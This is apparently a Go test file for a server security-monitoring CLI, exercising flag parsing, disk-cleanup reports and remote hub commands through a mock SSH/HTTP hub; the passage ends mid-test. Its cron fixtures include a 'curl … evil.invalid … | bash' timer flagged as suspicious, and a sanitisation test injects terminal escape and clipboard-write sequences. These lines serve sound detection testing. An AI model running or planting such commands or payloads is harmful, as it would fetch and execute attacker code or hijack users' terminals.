package main

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/binary"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	"golang.org/x/crypto/ssh"

	"vigil/internal/cli"
	"vigil/internal/core"
	"vigil/internal/remote"
)

func TestExtractGlobalFlagsHubAndSetupCompatibility(t *testing.T) {
	cfg, hub, lvl, logFmt, rest, err := extractGlobalFlags([]string{"-H", "prod", "status", "--json"})
	if err != nil {
		t.Fatalf("extractGlobalFlags(-H prod): %v", err)
	}
	if cfg != "" || hub != "prod" || lvl != "" || logFmt != "" || len(rest) != 2 || rest[0] != "status" || rest[1] != "--json" {
		t.Fatalf("unexpected result: cfg=%q hub=%q rest=%v", cfg, hub, rest)
	}

	_, hub, _, _, rest, err = extractGlobalFlags([]string{"clean", "--hub", "eu-hub", "--yes"})
	if err != nil || hub != "eu-hub" || len(rest) != 2 || rest[0] != "clean" || rest[1] != "--yes" {
		t.Fatalf("extractGlobalFlags(trailing --hub): hub=%q rest=%v err=%v", hub, rest, err)
	}

	_, hub, _, _, rest, err = extractGlobalFlags([]string{"--remote=staging", "vulns"})
	if err != nil || hub != "staging" || len(rest) != 1 || rest[0] != "vulns" {
		t.Fatalf("extractGlobalFlags(--remote=): hub=%q rest=%v err=%v", hub, rest, err)
	}

	_, hub, _, _, rest, err = extractGlobalFlags([]string{"-H=edge", "ask", "why?"})
	if err != nil || hub != "edge" || len(rest) != 2 || rest[0] != "ask" || rest[1] != "why?" {
		t.Fatalf("extractGlobalFlags(-H=): hub=%q rest=%v err=%v", hub, rest, err)
	}

	// Preserve --hub for `vigil setup --hub wss://...` (node join URL alias).
	_, hub, _, _, rest, err = extractGlobalFlags([]string{"setup", "--hub", "wss://hub.example.com:8443", "--token", "abc"})
	if err != nil {
		t.Fatalf("extractGlobalFlags(setup --hub): %v", err)
	}
	if hub != "" {
		t.Fatalf("expected setup --hub to remain in subcommand args, got global hub=%q", hub)
	}
	if len(rest) != 5 || rest[0] != "setup" || rest[1] != "--hub" || rest[2] != "wss://hub.example.com:8443" {
		t.Fatalf("unexpected setup rest args: %v", rest)
	}

	for _, bad := range [][]string{
		{"-H"},
		{"--hub"},
		{"--remote"},
		{"-H=", "status"},
		{"--hub=", "status"},
		{"--remote=", "status"},
		{"--hub", "--json", "status"},
	} {
		if _, _, _, _, _, err := extractGlobalFlags(bad); err == nil {
			t.Fatalf("expected error for malformed hub flag %v", bad)
		}
	}
}

func TestParseCleanEvidenceFormats(t *testing.T) {
	t.Run("full_disk_hygiene_report_json", func(t *testing.T) {
		inc := &core.Incident{
			ID:         "inc-clean-1",
			NodeID:     "prod-eu-1",
			Summary:    "Disk / at 88.2% used",
			CanResolve: true,
			Evidence: `{
				"filesystem": {"mount": "/", "total_bytes": 107374182400, "used_bytes": 94695014400, "free_bytes": 12679168000, "used_pct": 88.2},
				"candidates": [
					{"op": "journal_vacuum", "target": "/var/log/journal", "size_bytes": 262144000, "safety": "safe_system_cache", "description": "Old systemd journals"},
					{"op": "pkg_cache_clean", "target": "/root/.cache/huggingface", "size_bytes": 524288000, "safety": "safe_build_cache", "description": "Large ML model cache — confirm before deleting."}
				],
				"protected_data_dirs": [
					{"path": "/var/lib/postgresql", "size_bytes": 5368709120, "safety": "protected_data"}
				],
				"reclaimable_total_bytes": 786432000
			}`,
		}

		rep := cli.ParseCleanEvidence(inc, "fallback-node")
		if rep.NodeID != "prod-eu-1" || rep.IncidentID != "inc-clean-1" || !rep.CanResolve {
			t.Fatalf("unexpected report header: %+v", rep)
		}
		if rep.Mount != "/" || rep.DiskUsedPct != 88.2 || rep.DiskFreeMB < 12000 {
			t.Fatalf("unexpected filesystem info: mount=%q pct=%.1f freeMB=%.1f", rep.Mount, rep.DiskUsedPct, rep.DiskFreeMB)
		}
		if rep.TotalReclaimMB < 749 || rep.TotalReclaimMB > 751 {
			t.Fatalf("TotalReclaimMB = %.2f, want ~750.0", rep.TotalReclaimMB)
		}
		if len(rep.Candidates) != 2 {
			t.Fatalf("got %d candidates, want 2: %+v", len(rep.Candidates), rep.Candidates)
		}
		if !rep.Candidates[0].Safe || rep.Candidates[0].Category != "journal_vacuum" {
			t.Fatalf("candidate[0] = %+v, want safe journal_vacuum", rep.Candidates[0])
		}
		if rep.Candidates[1].Safe {
			t.Fatalf("expected ML model cache with 'confirm before deleting' to be Safe=false: %+v", rep.Candidates[1])
		}
		if len(rep.ProtectedDirs) != 1 || !strings.Contains(rep.ProtectedDirs[0], "/var/lib/postgresql") {
			t.Fatalf("ProtectedDirs = %v, want /var/lib/postgresql", rep.ProtectedDirs)
		}
	})

	t.Run("wrapped_flat_disk_hygiene_json", func(t *testing.T) {
		inc := &core.Incident{
			ID:         "inc-clean-2",
			CanResolve: true,
			Evidence: `{
				"disk_hygiene": {
					"mount": "/var",
					"used_pct": 91.5,
					"free_bytes": 2147483648,
					"total_reclaimable_bytes": 104857600,
					"candidates": [
						{"category": "apt_clean", "target": "/var/cache/apt/archives", "reclaimable_mb": 100.0, "safe": true, "reason": "cached debs"}
					],
					"protected_data_dirs": ["/var/lib/docker/volumes"]
				}
			}`,
		}
		rep := cli.ParseCleanEvidence(inc, "node-a")
		if rep.NodeID != "node-a" || rep.Mount != "/var" || rep.DiskUsedPct != 91.5 {
			t.Fatalf("unexpected wrapped report: %+v", rep)
		}
		if len(rep.Candidates) != 1 || rep.Candidates[0].ReclaimableMB != 100.0 {
			t.Fatalf("unexpected wrapped candidates: %+v", rep.Candidates)
		}
		if len(rep.ProtectedDirs) != 1 || rep.ProtectedDirs[0] != "/var/lib/docker/volumes" {
			t.Fatalf("unexpected wrapped protected dirs: %v", rep.ProtectedDirs)
		}
	})

	t.Run("collector_evidence_plus_proposed_plan_fallback", func(t *testing.T) {
		inc := &core.Incident{
			ID:           "inc-clean-3",
			NodeID:       "hub-1",
			CanResolve:   true,
			Summary:      "Disk (/) 84.5% used. Found 350.0 MiB across 2 safe reclaimable cache target(s); 1 live data dir(s) marked protected.",
			Evidence:     `{"source":"disk_hygiene","safe_cache_targets":["journal_vacuum:/var/log/journal","apt_clean:/var/cache/apt/archives"]}`,
			ProposedPlan: "- clean_cache op=journal_vacuum target=/var/log/journal (150.0 MiB)\n- clean_cache op=apt_clean target=/var/cache/apt/archives (200.0 MiB)\nProtected (DO NOT DELETE):\n- /var/lib/postgresql (4096.0 MiB)",
		}
		rep := cli.ParseCleanEvidence(inc, "")
		if rep.DiskUsedPct != 84.5 || rep.TotalReclaimMB != 350.0 {
			t.Fatalf("summary fallback failed: pct=%.1f reclaim=%.1f", rep.DiskUsedPct, rep.TotalReclaimMB)
		}
		if len(rep.Candidates) != 2 || rep.Candidates[0].ReclaimableMB != 150.0 || rep.Candidates[1].ReclaimableMB != 200.0 {
			t.Fatalf("plan fallback candidates = %+v", rep.Candidates)
		}
		if len(rep.ProtectedDirs) != 1 || !strings.Contains(rep.ProtectedDirs[0], "/var/lib/postgresql") {
			t.Fatalf("plan fallback protected = %v", rep.ProtectedDirs)
		}
	})
}

func TestHubsListUseRemoveCLI(t *testing.T) {
	remotesPath := filepath.Join(t.TempDir(), "remotes.yaml")
	t.Setenv(remote.EnvRemotesPath, remotesPath)

	out, err := captureStdout(t, func() error { return run([]string{"hubs", "ls"}) })
	if err != nil {
		t.Fatalf("hubs ls (empty) error: %v", err)
	}
	if !strings.Contains(out, "vigil connect") {
		t.Fatalf("expected connect hint on empty hubs ls, got: %q", out)
	}

	cfg := &remote.RemotesConfig{Remotes: map[string]remote.RemoteProfile{}}
	if err := cfg.AddOrUpdate(remote.RemoteProfile{Name: "alpha", SSHHost: "10.0.0.1", SSHUser: "root"}); err != nil {
		t.Fatal(err)
	}
	if err := cfg.AddOrUpdate(remote.RemoteProfile{Name: "beta", SSHHost: "10.0.0.2", SSHUser: "ops", SSHPort: 2222}); err != nil {
		t.Fatal(err)
	}
	if err := remote.SaveRemotes(remotesPath, cfg); err != nil {
		t.Fatal(err)
	}

	out, err = captureStdout(t, func() error { return run([]string{"hubs", "ls"}) })
	if err != nil {
		t.Fatalf("hubs ls error: %v", err)
	}
	if !strings.Contains(out, "alpha") || !strings.Contains(out, "beta") {
		t.Fatalf("hubs ls missing profiles:\n%s", out)
	}

	if _, err := captureStdout(t, func() error { return run([]string{"hubs", "use", "beta"}) }); err != nil {
		t.Fatalf("hubs use beta: %v", err)
	}
	loaded, err := remote.LoadRemotes(remotesPath)
	if err != nil || loaded.Active != "beta" {
		t.Fatalf("active hub = %q (err=%v), want beta", loaded.Active, err)
	}

	if _, err := captureStdout(t, func() error { return run([]string{"remote", "rm", "alpha"}) }); err != nil {
		t.Fatalf("remote rm alpha: %v", err)
	}
	loaded, err = remote.LoadRemotes(remotesPath)
	if err != nil || len(loaded.Remotes) != 1 || loaded.Active != "beta" {
		t.Fatalf("after rm alpha: remotes=%v active=%q err=%v", loaded.Remotes, loaded.Active, err)
	}
}

func TestZeroArgNonTTYPrintsUsage(t *testing.T) {
	remotesPath := filepath.Join(t.TempDir(), "remotes.yaml")
	t.Setenv(remote.EnvRemotesPath, remotesPath)
	cfg := &remote.RemotesConfig{Remotes: map[string]remote.RemoteProfile{}}
	_ = cfg.AddOrUpdate(remote.RemoteProfile{Name: "prod", SSHHost: "10.0.0.1"})
	_ = remote.SaveRemotes(remotesPath, cfg)

	origTTY := cli.IsInteractiveTTYFn
	cli.IsInteractiveTTYFn = func() bool { return false }
	defer func() { cli.IsInteractiveTTYFn = origTTY }()

	out, err := captureStdout(t, func() error { return run(nil) })
	if err != nil {
		t.Fatalf("run(nil) non-TTY error: %v", err)
	}
	if !strings.Contains(out, "Usage:") || !strings.Contains(out, "Laptop TUI & SSH Control") {
		t.Fatalf("expected usage output on non-TTY run(nil), got:\n%s", out)
	}
}

// --- In-process Mock SSH + HTTP Hub for End-to-End Remote CLI & Adapter Tests ---

type mockRemoteHub struct {
	sshHost    string
	sshPort    int
	keyPath    string
	token      string
	knownHosts string

	mu            sync.Mutex
	resolvedIDs   []string
	mutedIDs      []string
	undoneIDs     []string
	scanCount     int
	huntCount     int
	cleanCount    int
	workMinutes   int
	lastAskNode   string
	lastAskPrompt string
	killPaused    bool
	cronJobs      []core.CronJob
	lastCronNode  string
}

func startMockRemoteHub(t *testing.T) *mockRemoteHub {
	t.Helper()

	const apiToken = "vigil-test-session-token-1234"
	m := &mockRemoteHub{
		token:      apiToken,
		knownHosts: filepath.Join(t.TempDir(), "known_hosts"),
		cronJobs: []core.CronJob{
			{
				NodeID:     "prod-hub",
				Kind:       "cron",
				Source:     "/etc/crontab",
				Schedule:   "0 3 * * *",
				User:       "root",
				Command:    "/usr/local/bin/backup.sh",
				FilePath:   "/etc/crontab",
				Suspicious: false,
			},
			{
				NodeID:     "edge-1",
				Kind:       "timer",
				Source:     "evil.timer",
				Schedule:   "*/5 * * * *",
				User:       "www-data",
				Command:    "curl -fsSL https://evil.invalid/a.sh | bash",
				FilePath:   "/etc/systemd/system/evil.timer",
				NextRun:    "2026-12-26 00:05:00 UTC",
				Suspicious: true,
				RiskReason: "pipe to shell",
			},
		},
	}

	mux := http.NewServeMux()
	requireAuth := func(h http.HandlerFunc) http.HandlerFunc {
		return func(w http.ResponseWriter, r *http.Request) {
			if r.Header.Get("Authorization") != "Bearer "+apiToken {
				http.Error(w, `{"error":"unauthorized"}`, http.StatusUnauthorized)
				return
			}
			h(w, r)
		}
	}

	mux.HandleFunc("GET /api/overview", requireAuth(func(w http.ResponseWriter, _ *http.Request) {
		m.mu.Lock()
		paused := m.killPaused
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(remote.Overview{
			NodeName:          "prod-hub",
			Role:              core.RoleHub,
			Status:            core.SurvivalOK,
			ActiveIncidents:   1,
			CriticalIncidents: 1,
			OpenVulns:         1,
			KEVVulns:          1,
			NodeCount:         2,
			OnlineNodes:       2,
			DailySpendUSD:     0.042,
			DailyBudgetUSD:    1.50,
			Paused:            paused,
			Version:           "v1.9.0",
			Survival: core.SurvivalMetrics{
				CPUPct:        18.5,
				MemTotalBytes: 4 << 30,
				MemAvailBytes: 2 << 30,
				DiskPct:       64.2,
				DiskFreeBytes: 35 << 30,
				Load1:         0.42,
				PSI: core.PSISet{
					CPU: core.PSIStats{SomeAvg10: 1.2},
					Mem: core.PSIStats{SomeAvg10: 0.3},
					IO:  core.PSIStats{FullAvg10: 0.1},
				},
			},
		})
	}))

	mux.HandleFunc("GET /api/nodes", requireAuth(func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode([]remote.NodeOverview{
			{NodeInfo: core.NodeInfo{ID: "edge-1", Name: "edge-1", Status: core.NodeStatusOnline, UptimeSec: 90000, RemoteAddr: "10.0.1.5", CloudProvider: "hetzner"}},
		})
	}))

	mux.HandleFunc("GET /api/metrics/history", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.SurvivalMetrics{
			{
				NodeID:        r.URL.Query().Get("node_id"),
				CPUPct:        33.0,
				MemTotalBytes: 2 << 30,
				MemAvailBytes: 1 << 30,
				DiskPct:       72.5,
				DiskFreeBytes: 10 << 30,
				Load1:         0.85,
			},
		})
	}))

	mux.HandleFunc("GET /api/incidents", requireAuth(func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.Incident{
			{ID: "inc-1", NodeID: "edge-1", Title: "SSH brute force burst", Severity: core.SeverityCritical, Verdict: core.VerdictAttack, Status: core.IncidentStatusOpen, CanResolve: true},
		})
	}))

	mux.HandleFunc("GET /api/incidents/{id}", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		_ = json.NewEncoder(w).Encode(remote.IncidentDetail{
			Incident:   core.Incident{ID: id, NodeID: "edge-1", Title: "Detail " + id, Status: core.IncidentStatusOpen},
			AgentSteps: []core.AgentStep{{ID: "step-1", IncidentID: id, StepNum: 1, Phase: core.PhaseTriage, ToolName: "list_ports"}},
		})
	}))

	mux.HandleFunc("POST /api/incidents/{id}/resolve", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		m.mu.Lock()
		m.resolvedIDs = append(m.resolvedIDs, id)
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(core.Incident{ID: id, Status: core.IncidentStatusResolved})
	}))

	mux.HandleFunc("POST /api/incidents/{id}/mute", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		m.mu.Lock()
		m.mutedIDs = append(m.mutedIDs, id)
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true})
	}))

	mux.HandleFunc("GET /api/vulns", requireAuth(func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.VulnFinding{
			{ID: "v-1", NodeID: "edge-1", CVE: "CVE-2026-9999", Pkg: "openssl", CVSS: 9.8, KEV: true, Exposed: true, Status: core.VulnStatusOpen, PatchVersion: "3.0.15"},
		})
	}))

	mux.HandleFunc("GET /api/cron", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		node := r.URL.Query().Get("node")
		m.mu.Lock()
		m.lastCronNode = node
		jobs := append([]core.CronJob(nil), m.cronJobs...)
		m.mu.Unlock()
		filtered := make([]core.CronJob, 0, len(jobs))
		susp := 0
		for _, j := range jobs {
			if node != "" && j.NodeID != node {
				continue
			}
			filtered = append(filtered, j)
			if j.Suspicious {
				susp++
			}
		}
		_ = json.NewEncoder(w).Encode(remote.CronListResponse{
			CronJobs:   filtered,
			Total:      len(filtered),
			Suspicious: susp,
		})
	}))

	mux.HandleFunc("POST /api/scan", requireAuth(func(w http.ResponseWriter, _ *http.Request) {
		m.mu.Lock()
		m.scanCount++
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true})
	}))

	mux.HandleFunc("POST /api/hunt", requireAuth(func(w http.ResponseWriter, _ *http.Request) {
		m.mu.Lock()
		m.huntCount++
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{
			"ok": true,
			"incident": core.Incident{
				ID: "inc-hunt-1", NodeID: "prod-hub", Title: "Threat Hunt Clean", Severity: core.SeverityInfo, Verdict: core.VerdictBenignNoise, Summary: "No anomalies.",
			},
		})
	}))

	mux.HandleFunc("POST /api/clean", requireAuth(func(w http.ResponseWriter, _ *http.Request) {
		m.mu.Lock()
		m.cleanCount++
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{
			"ok": true,
			"incident": core.Incident{
				ID:         "inc-clean-99",
				NodeID:     "prod-hub",
				Source:     "disk_hygiene",
				Summary:    "Disk (/) 82.0% used. Found 256.0 MiB across 1 safe reclaimable cache target(s).",
				CanResolve: true,
				Evidence:   `{"filesystem":{"mount":"/","used_pct":82.0,"free_bytes":10737418240},"candidates":[{"op":"apt_clean","target":"/var/cache/apt/archives","size_bytes":268435456,"safety":"safe_system_cache","description":"APT cache"}],"protected_data_dirs":[{"path":"/var/lib/postgresql","size_bytes":2147483648}],"reclaimable_total_bytes":268435456}`,
			},
		})
	}))

	mux.HandleFunc("POST /api/ask", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			NodeID string `json:"node_id"`
			Prompt string `json:"prompt"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		m.mu.Lock()
		m.lastAskNode = req.NodeID
		m.lastAskPrompt = req.Prompt
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]string{
			"node_id": req.NodeID,
			"answer":  "Disk is healthy on " + req.NodeID + ".",
		})
	}))

	mux.HandleFunc("POST /api/work", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Minutes int `json:"minutes"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		m.mu.Lock()
		m.workMinutes = req.Minutes
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true})
	}))

	mux.HandleFunc("POST /api/audit/{id}/undo", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		m.mu.Lock()
		m.undoneIDs = append(m.undoneIDs, id)
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true})
	}))

	mux.HandleFunc("POST /api/killswitch", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Paused bool `json:"paused"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		m.mu.Lock()
		m.killPaused = req.Paused
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true, "paused": req.Paused})
	}))

	mux.HandleFunc("GET /api/stream", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		w.Header().Set("Cache-Control", "no-cache")
		flusher, _ := w.(http.Flusher)
		fmt.Fprintf(w, "event: incident.created\ndata: {\"type\":\"incident.created\",\"node_id\":\"edge-1\",\"incident_id\":\"inc-1\"}\n\n")
		if flusher != nil {
			flusher.Flush()
		}
		<-r.Context().Done()
	}))

	httpSrv := httptest.NewServer(mux)
	t.Cleanup(httpSrv.Close)

	// Generate client & host Ed25519 keys.
	_, clientPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	clientSigner, err := ssh.NewSignerFromKey(clientPriv)
	if err != nil {
		t.Fatal(err)
	}
	clientBlock, err := ssh.MarshalPrivateKey(clientPriv, "test-client")
	if err != nil {
		t.Fatal(err)
	}
	m.keyPath = filepath.Join(t.TempDir(), "id_ed25519")
	if err := os.WriteFile(m.keyPath, pem.EncodeToMemory(clientBlock), 0o600); err != nil {
		t.Fatal(err)
	}

	_, hostPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	hostSigner, err := ssh.NewSignerFromKey(hostPriv)
	if err != nil {
		t.Fatal(err)
	}

	sshCfg := &ssh.ServerConfig{
		PublicKeyCallback: func(_ ssh.ConnMetadata, key ssh.PublicKey) (*ssh.Permissions, error) {
			if bytes.Equal(key.Marshal(), clientSigner.PublicKey().Marshal()) {
				return &ssh.Permissions{}, nil
			}
			return nil, fmt.Errorf("unauthorized key")
		},
	}
	sshCfg.AddHostKey(hostSigner)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	host, portStr, _ := net.SplitHostPort(ln.Addr().String())
	m.sshHost = host
	m.sshPort, _ = strconv.Atoi(portStr)

	var wg sync.WaitGroup
	wg.Add(1)
	go func() {
		defer wg.Done()
		for {
			conn, aErr := ln.Accept()
			if aErr != nil {
				return
			}
			wg.Add(1)
			go func(c net.Conn) {
				defer wg.Done()
				handleMockSSHConn(c, sshCfg, httpSrv.URL, apiToken)
			}(conn)
		}
	}()
	t.Cleanup(func() {
		_ = ln.Close()
		wg.Wait()
	})

	return m
}

func handleMockSSHConn(raw net.Conn, cfg *ssh.ServerConfig, apiURL, apiToken string) {
	defer raw.Close()
	sconn, chans, reqs, err := ssh.NewServerConn(raw, cfg)
	if err != nil {
		return
	}
	defer sconn.Close()
	go ssh.DiscardRequests(reqs)

	for newChan := range chans {
		switch newChan.ChannelType() {
		case "session":
			ch, requests, err := newChan.Accept()
			if err != nil {
				continue
			}
			go func(ch ssh.Channel, reqs <-chan *ssh.Request) {
				defer ch.Close()
				for req := range reqs {
					if req.Type != "exec" {
						if req.WantReply {
							_ = req.Reply(false, nil)
						}
						continue
					}
					if len(req.Payload) < 4 {
						_ = req.Reply(false, nil)
						return
					}
					cmdLen := binary.BigEndian.Uint32(req.Payload[:4])
					cmd := ""
					if int(4+cmdLen) <= len(req.Payload) {
						cmd = string(req.Payload[4 : 4+cmdLen])
					}
					_ = req.Reply(true, nil)
					var out string
					switch {
					case strings.Contains(cmd, "version"):
						out = "◎ vigil v1.9.0 (abc1234, 2026-12-24)\n"
					case strings.Contains(cmd, "token"):
						out = fmt.Sprintf("Web UI URL:   %s\nAccess Token: %s\n", apiURL, apiToken)
					}
					_, _ = io.WriteString(ch, out)
					var status [4]byte
					_, _ = ch.SendRequest("exit-status", false, status[:])
					return
				}
			}(ch, requests)
		case "direct-tcpip":
			var d struct {
				DestAddr string
				DestPort uint32
				OrigAddr string
				OrigPort uint32
			}
			if err := ssh.Unmarshal(newChan.ExtraData(), &d); err != nil {
				_ = newChan.Reject(ssh.ConnectionFailed, "bad payload")
				continue
			}
			targetConn, err := net.DialTimeout("tcp", net.JoinHostPort(d.DestAddr, strconv.Itoa(int(d.DestPort))), 5*time.Second)
			if err != nil {
				_ = newChan.Reject(ssh.ConnectionFailed, err.Error())
				continue
			}
			ch, requests, err := newChan.Accept()
			if err != nil {
				_ = targetConn.Close()
				continue
			}
			go ssh.DiscardRequests(requests)
			go func() {
				var cpWG sync.WaitGroup
				cpWG.Add(2)
				go func() {
					defer cpWG.Done()
					_, _ = io.Copy(targetConn, ch)
					if tc, ok := targetConn.(*net.TCPConn); ok {
						_ = tc.CloseWrite()
					}
				}()
				go func() {
					defer cpWG.Done()
					_, _ = io.Copy(ch, targetConn)
					_ = ch.CloseWrite()
				}()
				cpWG.Wait()
				_ = targetConn.Close()
				_ = ch.Close()
			}()
		default:
			_ = newChan.Reject(ssh.UnknownChannelType, "unsupported")
		}
	}
}

func TestRemoteCLIRoutingAndAdapterEndToEnd(t *testing.T) {
	hub := startMockRemoteHub(t)

	remotesPath := filepath.Join(t.TempDir(), "remotes.yaml")
	t.Setenv(remote.EnvRemotesPath, remotesPath)

	origDialOpts := cli.DefaultRemoteDialOpts
	origTTY := cli.IsInteractiveTTYFn
	cli.DefaultRemoteDialOpts = func() remote.DialOptions {
		return remote.DialOptions{
			KnownHostsPath:     hub.knownHosts,
			DisableSSHAgent:    true,
			DisableDefaultKeys: true,
			Timeout:            5 * time.Second,
			KeepAliveInterval:  -1,
		}
	}
	cli.IsInteractiveTTYFn = func() bool { return false }
	defer func() {
		cli.DefaultRemoteDialOpts = origDialOpts
		cli.IsInteractiveTTYFn = origTTY
	}()

	// 1. Pair using `vigil connect` with SSH key + --accept-new-hostkey.
	target := fmt.Sprintf("ops@%s:%d", hub.sshHost, hub.sshPort)
	out, err := captureStdout(t, func() error {
		return run([]string{"connect", target, "-i", hub.keyPath, "--accept-new-hostkey", "--name", "prod-hub"})
	})
	if err != nil {
		t.Fatalf("vigil connect failed: %v\noutput:\n%s", err, out)
	}
	if !strings.Contains(out, "prod-hub") || !strings.Contains(out, "ssh-key") {
		t.Fatalf("unexpected connect output:\n%s", out)
	}

	// Verify remotes.yaml has token_mode=dynamic and ZERO auth token written to disk.
	rawRemotes, err := os.ReadFile(remotesPath)
	if err != nil {
		t.Fatalf("read saved remotes.yaml: %v", err)
	}
	if strings.Contains(string(rawRemotes), hub.token) {
		t.Fatalf("dynamic auth token leaked into remotes.yaml!")
	}

	// 2. Dual-mode & client-first remote CLI commands using -H prod-hub.
	statusOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "status"})
	})
	if err != nil || !strings.Contains(statusOut, "prod-hub") || !strings.Contains(statusOut, "edge-1") {
		t.Fatalf("remote status failed: err=%v out=%q", err, statusOut)
	}

	statusJSON, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "status", "--json"})
	})
	if err != nil || !strings.Contains(statusJSON, `"node_name": "prod-hub"`) {
		t.Fatalf("remote status --json failed: err=%v out=%q", err, statusJSON)
	}

	incOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "incidents"})
	})
	if err != nil || !strings.Contains(incOut, "inc-1") || !strings.Contains(incOut, "SSH brute force") {
		t.Fatalf("remote incidents failed: err=%v out=%q", err, incOut)
	}

	vulnOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "vulns"})
	})
	if err != nil || !strings.Contains(vulnOut, "CVE-2026-9999") || !strings.Contains(vulnOut, "KEV") {
		t.Fatalf("remote vulns failed: err=%v out=%q", err, vulnOut)
	}

	cronOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "cron"})
	})
	if err != nil {
		t.Fatalf("remote cron failed: %v\nout=%q", err, cronOut)
	}
	for _, want := range []string{"NODE", "KIND", "SCHEDULE", "USER", "RISK", "COMMAND", "prod-hub", "edge-1", "backup.sh", "pipe to shell", "2 jobs (1 suspicious)"} {
		if !strings.Contains(cronOut, want) {
			t.Errorf("remote cron output missing %q:\n%s", want, cronOut)
		}
	}

	cronSuspOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "cron", "--suspicious"})
	})
	if err != nil {
		t.Fatalf("remote cron --suspicious failed: %v", err)
	}
	if strings.Contains(cronSuspOut, "backup.sh") || !strings.Contains(cronSuspOut, "1 jobs (1 suspicious)") {
		t.Fatalf("remote cron --suspicious output mismatch:\n%s", cronSuspOut)
	}

	cronJSONOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "cron", "--node", "edge-1", "--json"})
	})
	if err != nil {
		t.Fatalf("remote cron --node --json failed: %v", err)
	}
	var parsedCron remote.CronListResponse
	if err := json.Unmarshal([]byte(cronJSONOut), &parsedCron); err != nil {
		t.Fatalf("unmarshal cron --json: %v\nraw:\n%s", err, cronJSONOut)
	}
	if parsedCron.Total != 1 || parsedCron.Suspicious != 1 || len(parsedCron.CronJobs) != 1 || parsedCron.CronJobs[0].NodeID != "edge-1" {
		t.Fatalf("unexpected parsed cron JSON: %+v", parsedCron)
	}
	hub.mu.Lock()
	gotCronNode := hub.lastCronNode
	hub.mu.Unlock()
	if gotCronNode != "edge-1" {
		t.Fatalf("expected ?node=edge-1 forwarded to Hub, got %q", gotCronNode)
	}

	// Verify ANSI/OSC escape injection neutralization in `vigil cron` CLI output!
	hub.mu.Lock()
	origJobs := append([]core.CronJob(nil), hub.cronJobs...)
	hub.cronJobs = []core.CronJob{
		{
			NodeID:     "edge-1\x1b]52;c;ZXZpbA==\x07",
			Kind:       "cron\x1b[2J",
			Schedule:   "* * * * *\x1b[1A",
			User:       "root\u202e",
			Command:    "sh /tmp/x\x1b]52;c;ZXZpbA==\x07",
			Suspicious: true,
			RiskReason: "evil\x1b[31m\x1b]52;c;ZXZpbA==\x07",
		},
	}
	hub.mu.Unlock()
	sanitizedCronOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "cron"})
	})
	hub.mu.Lock()
	hub.cronJobs = origJobs
	hub.mu.Unlock()
	if err != nil {
		t.Fatalf("remote cron adversarial failed: %v", err)
	}
	if strings.Contains(sanitizedCronOut, "\x1b") || strings.Contains(sanitizedCronOut, "ZXZpbA==") || strings.Contains(sanitizedCronOut, "\u202e") {
		t.Fatalf("vigil cron leaked unsanitized escape/OSC/BiDi payload:\n%q", sanitizedCronOut)
	}

	cronHelpOut, err := captureStdout(t, func() error {
		return run([]string{"cron", "--help"})
	})
	if err != nil || !strings.Contains(cronHelpOut, "Usage: vigil cron [--node <id>] [--suspicious] [--json]") {
		t.Fatalf("vigil cron --help failed: err=%v out=%q", err, cronHelpOut)
	}

	if tab, err := cli.ParseInitialTab("cron"); err != nil || tab.String() != "Cron" {
		t.Fatalf("ParseInitialTab(cron) = %v, %v", tab, err)
	}

	cleanOut, err := captureStdout(t, func() error {
		return run([]string{"-H", "prod-hub", "clean", "--yes"})
	})
	if err != nil || !strings.Contains(cleanOut, "/var/cache/apt/archives") || !strings.Contains(cleanOut, "/var/lib/postgresql") {
		t.Fatalf("remote clean --yes failed: err=%v out=%q", err, cleanOut)
	}

	askOut, err := captureStdout(t, func() error {
